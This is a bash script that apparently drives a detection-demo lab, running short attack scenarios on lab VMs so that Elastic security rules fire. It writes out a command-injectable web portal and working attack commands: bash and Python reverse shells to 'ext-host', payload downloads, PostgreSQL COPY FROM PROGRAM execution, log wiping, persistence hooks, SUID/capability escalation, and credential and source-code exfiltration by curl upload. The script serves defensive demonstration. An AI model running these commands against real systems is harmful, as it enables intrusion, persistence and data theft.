#!/usr/bin/env bash
# (Console messages are in English: the panel shows them and the customer may see them.)
# Catalog of SHORT on-demand SCENARIOS (1-2 min each), to show different alert families live.
# Everything is harmless: system commands with arguments that match Elastic prebuilt rules, decoy files
# that point at /bin/true, and the fake C2 on ext-host. Each scenario has its own cleanup. Metadata (story, expected
# rules, what to say) lives in scenarios.json, which the panel (panel.sh) also reads.
# Usage: ./09_scenarios.sh list | run <id> | clean <id> | clean-all
#   ids: webapp-rce  pg-rce  log-wipe  persistence  privesc  cred-hunt  tunnel
set -uo pipefail; export COPYFILE_DISABLE=1
cd "$(dirname "$0")"
log() { printf '\033[1;36m[%s] %s\033[0m\n' "$(date +%T)" "$*"; }
X() { local vm=$1; shift; multipass exec "$vm" -- sudo bash -c "$*"$'\n'true </dev/null; }
IDS="webapp-rce pg-rce log-wipe persistence privesc cred-hunt tunnel"
WEB=web-prod01   # hostname: resolved by the lab /etc/hosts (IPs change from one Mac to another)

# ---------- webapp-rce (web-prod01): command injection in an internal Python portal behind nginx ----------
run_webapp_rce() {
  log "web-prod01: starting the internal diagnostics portal (Python as www-data, published by nginx on :8088)"
  X az-web-prod01 'mkdir -p /opt/acme-portal; cat > /opt/acme-portal/app.py <<"P"
# ACME internal diagnostics portal (demo). INTENTIONALLY VULNERABLE: command injection in ?host= (lab only).
from http.server import BaseHTTPRequestHandler, HTTPServer
import subprocess, urllib.parse
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        u = urllib.parse.urlparse(self.path); q = urllib.parse.parse_qs(u.query)
        if u.path.endswith("/diag"):
            out = subprocess.run("ping -c1 -W1 " + q.get("host", ["127.0.0.1"])[0], shell=True, capture_output=True, timeout=30).stdout
        else:
            out = b"ACME diagnostics portal v1.2\n"
        self.send_response(200); self.end_headers(); self.wfile.write(out)
HTTPServer(("127.0.0.1", 8081), H).serve_forever()
P
cat > /etc/nginx/conf.d/acme-portal.conf <<"N"
server { listen 8088; location /portal/ { proxy_pass http://127.0.0.1:8081; } }
N
nginx -t -q && systemctl reload nginx
systemctl is-active -q acme-portal || systemd-run -q --unit=acme-portal --uid=www-data --gid=www-data /usr/bin/python3 /opt/acme-portal/app.py; sleep 2'
  log "ext-host: exploiting the portal's ?host= parameter (command injection)"
  X az-attacker "
c() { curl -s -m 40 -G http://$WEB:8088/portal/diag --data-urlencode \"host=127.0.0.1; \$1\" | tail -5; sleep 4; }
c 'id; whoami; uname -a'
c 'cat /etc/passwd; ls -la /opt /var/www'
c 'curl -s http://ext-host:8080/p/nodeupd.py -o /tmp/.wsupd.py; ls -la /tmp/.wsupd.py'
c 'timeout 8 bash -c \"bash -i >& /dev/tcp/ext-host/4444 0>&1\"'
c 'timeout 5 python3 -c \"import socket,os,subprocess;s=socket.socket();s.connect((\\\"ext-host\\\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);subprocess.call([\\\"/bin/sh\\\",\\\"-i\\\"])\"'"
  X az-web-prod01 'systemctl stop acme-portal 2>/dev/null; true'
}
clean_webapp_rce() { X az-web-prod01 'systemctl stop acme-portal 2>/dev/null; systemctl reset-failed acme-portal 2>/dev/null; rm -f /etc/nginx/conf.d/acme-portal.conf /tmp/.wsupd.py; rm -rf /opt/acme-portal; nginx -t -q && systemctl reload nginx'; }

# ---------- pg-rce (db-prod01): command execution from PostgreSQL with COPY ... FROM PROGRAM ----------
run_pg_rce() {
  log "db-prod01: with stolen DB credentials the attacker runs COPY ... FROM PROGRAM (postgres spawns a shell)"
  X az-db-prod01 'cd /tmp; systemctl is-active -q postgresql || systemctl start postgresql
sudo -u postgres psql -qX -c "DROP TABLE IF EXISTS az_cmd; CREATE TABLE az_cmd(o text);"
sudo -u postgres psql -qX -c "COPY az_cmd FROM PROGRAM '\''echo ok; id; hostname; uname -a'\'';"; sleep 4
sudo -u postgres psql -qX -c "COPY az_cmd FROM PROGRAM '\''echo ok; cat /etc/passwd | tail -5; ls -la /srv/backups 2>/dev/null'\'';"; sleep 4
sudo -u postgres psql -qX -c "COPY az_cmd FROM PROGRAM '\''echo ok; curl -s http://ext-host:8080/p/s.sh -o /tmp/.pgs.sh; ls -la /tmp/.pgs.sh'\'';"; sleep 4
sudo -u postgres psql -qX -c "COPY az_cmd FROM PROGRAM '\''echo ok; timeout 5 bash -c \"bash -i >& /dev/tcp/ext-host/4444 0>&1\" ; true'\'';"
sudo -u postgres psql -qX -Atc "SELECT count(*) FROM az_cmd;"'
}
clean_pg_rce() { X az-db-prod01 'cd /tmp; sudo -u postgres psql -qX -c "DROP TABLE IF EXISTS az_cmd;" 2>/dev/null; rm -f /tmp/.pgs.sh'; }

# ---------- log-wipe (web-prod01): anti-forensics ----------
run_log_wipe() {
  log "web-prod01: attacker covers tracks (syslog, journal, btmp, dmesg, shell history, timestomping)"
  X az-web-prod01 'echo "<?php /* cache */ ?>" > /var/www/html/.cache.php
systemctl stop rsyslog; sleep 3
journalctl --vacuum-time=30d >/dev/null 2>&1; sleep 2
dmesg -C; sleep 2
rm -f /var/log/btmp; sleep 2
touch -r /usr/sbin/nginx /var/www/html/.cache.php; sleep 2
sudo -u deploy ln -sf /dev/null /home/deploy/.bash_history; sleep 2
systemctl start rsyslog'
}
clean_log_wipe() { X az-web-prod01 'systemctl start rsyslog; [ -f /var/log/btmp ] || install -m 660 -o root -g utmp /dev/null /var/log/btmp; [ -L /home/deploy/.bash_history ] && rm -f /home/deploy/.bash_history; rm -f /var/www/html/.cache.php'; }

# ---------- persistence (dev-ws01): five persistence mechanisms at once ----------
PERSIST_FILES="/etc/systemd/system/gyp-cache.timer /etc/systemd/system/gyp-cache.service /etc/udev/rules.d/75-gyp-net.rules /etc/update-motd.d/99-gyp-sysinfo /etc/apt/apt.conf.d/99gyp-update /etc/profile.d/gyp-env.sh /usr/local/lib/.gyp-helper"
run_persistence() {
  log "dev-ws01: attacker (already root) plants 5 persistence mechanisms pointing at the same hidden helper"
  X az-dev-ws01 'printf "#!/bin/sh\n# gyp helper (demo: does nothing)\nexit 0\n" > /usr/local/lib/.gyp-helper; chmod 755 /usr/local/lib/.gyp-helper
T=$(mktemp -d)
printf "[Unit]\nDescription=node-gyp cache refresh\n[Timer]\nOnBootSec=5min\nOnUnitActiveSec=1h\n[Install]\nWantedBy=timers.target\n" > $T/t
printf "[Unit]\nDescription=node-gyp cache refresh\n[Service]\nExecStart=/usr/local/lib/.gyp-helper\n" > $T/s
cp $T/s /etc/systemd/system/gyp-cache.service; cp $T/t /etc/systemd/system/gyp-cache.timer; sleep 3
echo "ACTION==\"add\", SUBSYSTEM==\"net\", RUN+=\"/usr/local/lib/.gyp-helper\"" > $T/u; cp $T/u /etc/udev/rules.d/75-gyp-net.rules; sleep 3
printf "#!/bin/sh\n/usr/local/lib/.gyp-helper >/dev/null 2>&1 &\n" > $T/m; cp $T/m /etc/update-motd.d/99-gyp-sysinfo; chmod 755 /etc/update-motd.d/99-gyp-sysinfo; sleep 3
echo "APT::Update::Pre-Invoke {\"/usr/local/lib/.gyp-helper || true\";};" > $T/a; cp $T/a /etc/apt/apt.conf.d/99gyp-update; sleep 3
echo "(/usr/local/lib/.gyp-helper >/dev/null 2>&1 &)" > $T/p; cp $T/p /etc/profile.d/gyp-env.sh
rm -rf $T'
}
clean_persistence() { X az-dev-ws01 "rm -f $PERSIST_FILES"; }

# ---------- privesc (ci-build01): capabilities and SUID ----------
run_privesc() {
  log "ci-build01: privilege-escalation backdoors (python with cap_setuid, SUID bash) used from the jenkins account"
  X az-ci-build01 'cp /usr/bin/python3 /var/tmp/.python3; setcap cap_setuid+ep /var/tmp/.python3; sleep 3
cp /bin/bash /var/tmp/.sysbash; chmod u+s /var/tmp/.sysbash; sleep 3
cd /tmp; sudo -u jenkins /var/tmp/.python3 -c "import os;os.setuid(0);os.system(\"id; cat /etc/shadow | head -2\")"; sleep 3
sudo -u jenkins /var/tmp/.sysbash -p -c "id; whoami"'
}
clean_privesc() { X az-ci-build01 'rm -f /var/tmp/.python3 /var/tmp/.sysbash'; }

# ---------- cred-hunt (ci-build01): secret hunting and exfiltration ----------
run_cred_hunt() {
  log "ci-build01: hunting for private keys and secrets on the CI server, exfiltration to ext-host"
  X az-ci-build01 'cd /tmp; sudo -u jenkins find /home /root /etc/ssh -name "id_rsa*" -o -name "id_ed25519*" 2>/dev/null; sleep 3
grep -rIl --exclude-dir=proc "password" /etc /opt /home/jenkins 2>/dev/null | head -20 > /tmp/.ci-loot.txt; sleep 2
grep -rIl "token" /home /opt 2>/dev/null | head -20 >> /tmp/.ci-loot.txt; sleep 2
tar czf /tmp/.ci-loot.tgz -C /tmp .ci-loot.txt /home/jenkins/.ssh 2>/dev/null; curl -s -T /tmp/.ci-loot.tgz http://ext-host:8080/u/ci-loot.tgz'
}
clean_cred_hunt() { X az-ci-build01 'rm -f /tmp/.ci-loot.txt /tmp/.ci-loot.tgz'; }

# ---------- tunnel (dev-ws01): SSH tunnels to the attacker infrastructure ----------
run_tunnel() {
  log "dev-ws01: reverse and port-forward SSH tunnels to ext-host (pivot to the production DB)"
  X az-dev-ws01 'cd /tmp; O="-o BatchMode=yes -o ConnectTimeout=4 -o StrictHostKeyChecking=no"
sudo -u mgarcia timeout 8 ssh $O -N -R 9022:127.0.0.1:22 tunnel@ext-host; sleep 3
sudo -u mgarcia timeout 8 ssh $O -N -L 127.0.0.1:15432:db-prod01:5432 tunnel@ext-host; sleep 3
sudo -u mgarcia timeout 8 ssh $O -o ExitOnForwardFailure=yes -o DynamicForward=1080 -N tunnel@ext-host; sleep 3
tar czf /tmp/.pp.tgz -C /home/mgarcia/projects payments-portal 2>/dev/null; sudo -u mgarcia curl -s -T /tmp/.pp.tgz http://ext-host:8080/u/payments-portal.tgz; true'
}
clean_tunnel() { X az-dev-ws01 'rm -f /tmp/.pp.tgz'; }

fn() { echo "$1" | tr - _; }
case "${1:-}" in
  list) for i in $IDS; do echo "$i"; done;;
  run)  [ -n "${2:-}" ] && echo " $IDS " | grep -q " $2 " || { echo "unknown id: ${2:-}  (ids: $IDS)"; exit 1; }
        # C2 only if it is not already active (several lib_c2.sh at once overwrite each other tarball and multipass exec spins forever)
        [ "$(multipass exec az-attacker -- bash -c 'systemctl is-active az-c2 az-listener | grep -c ^active; true' </dev/null)" = 2 ] || ./lib_c2.sh >/dev/null 2>&1
        log "== Scenario $2 =="; "run_$(fn "$2")"; log "== Scenario $2 done. Detections appear within ~5 min (rule cycle) =="; ;;
  clean) "clean_$(fn "$2")"; echo "cleaned up: $2";;
  clean-all) for i in $IDS; do "clean_$(fn "$i")" & done; wait; echo "all scenarios cleaned up";;
  *) echo "usage: $0 list | run <id> | clean <id> | clean-all   (ids: $IDS)"; exit 1;;
esac
